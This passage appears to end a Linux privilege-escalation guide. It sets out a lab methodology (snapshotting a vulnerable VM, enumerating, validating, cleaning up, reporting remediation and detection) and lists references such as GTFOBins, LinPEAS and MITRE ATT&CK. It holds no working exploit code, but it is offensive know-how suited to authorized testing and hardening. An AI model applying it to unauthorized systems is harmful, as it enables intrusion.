1. Snapshot a deliberately vulnerable Linux lab VM (SUID, capabilities, sudo misconfig, writable cron, container socket, old kernel).
2. Enumerate manually first; save outputs with timestamps; then compare with LinPEAS/pspy/LinEnum.
3. Validate each candidate in isolation; record exact command, privilege transition (`id` before/after), and required preconditions.
4. Prefer configuration/SUID/sudo abuse over kernel exploits; never run a kernel PoC without matching build and snapshot.
5. Document generated artifacts (files, users, scheduled jobs, services, sockets, processes) and remove them.
6. Report: root cause, affected file/service/package, proof, impact, remediation (patch, remove capability/SUID, fix permissions, restrict sudoers, harden systemd/cron/containers), and detection guidance (auditd rules, file integrity monitoring, process lineage, package inventory).

---

## References

- GTFOBins — [Unix Binaries Security Bypass Catalog](https://gtfobins.github.io/)
- HackTricks — [Linux Privilege Escalation Checklist](https://hacktricks.wiki/en/linux-hardening/main-system-information/linux-privilege-escalation-checklist.html)
- MITRE ATT&CK — [T1548.001/003: Setuid & Sudo](https://attack.mitre.org/techniques/T1548/) & [T1611: Escape to Host](https://attack.mitre.org/techniques/T1611/)
- Linux man-pages — [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) and [sudoers(5)](https://www.sudo.ws/docs/man/sudoers.man/)
- PEASS-ng — [LinPEAS](https://github.com/peass-ng/PEASS-ng)
- `pspy` — [Monitor Linux processes without root](https://github.com/DominicBreuker/pspy)
- `linux-exploit-suggester` — [mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)
- Kubernetes Documentation — [Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/) and [RBAC Authorization](https://kubernetes.io/docs/reference/access-authn-authz/rbac/)
- Kubernetes — [`kube-bench`](https://github.com/aquasecurity/kube-bench), [`kube-hunter`](https://github.com/aquasecurity/kube-hunter), [`peirates`](https://github.com/inguardians/peirates)
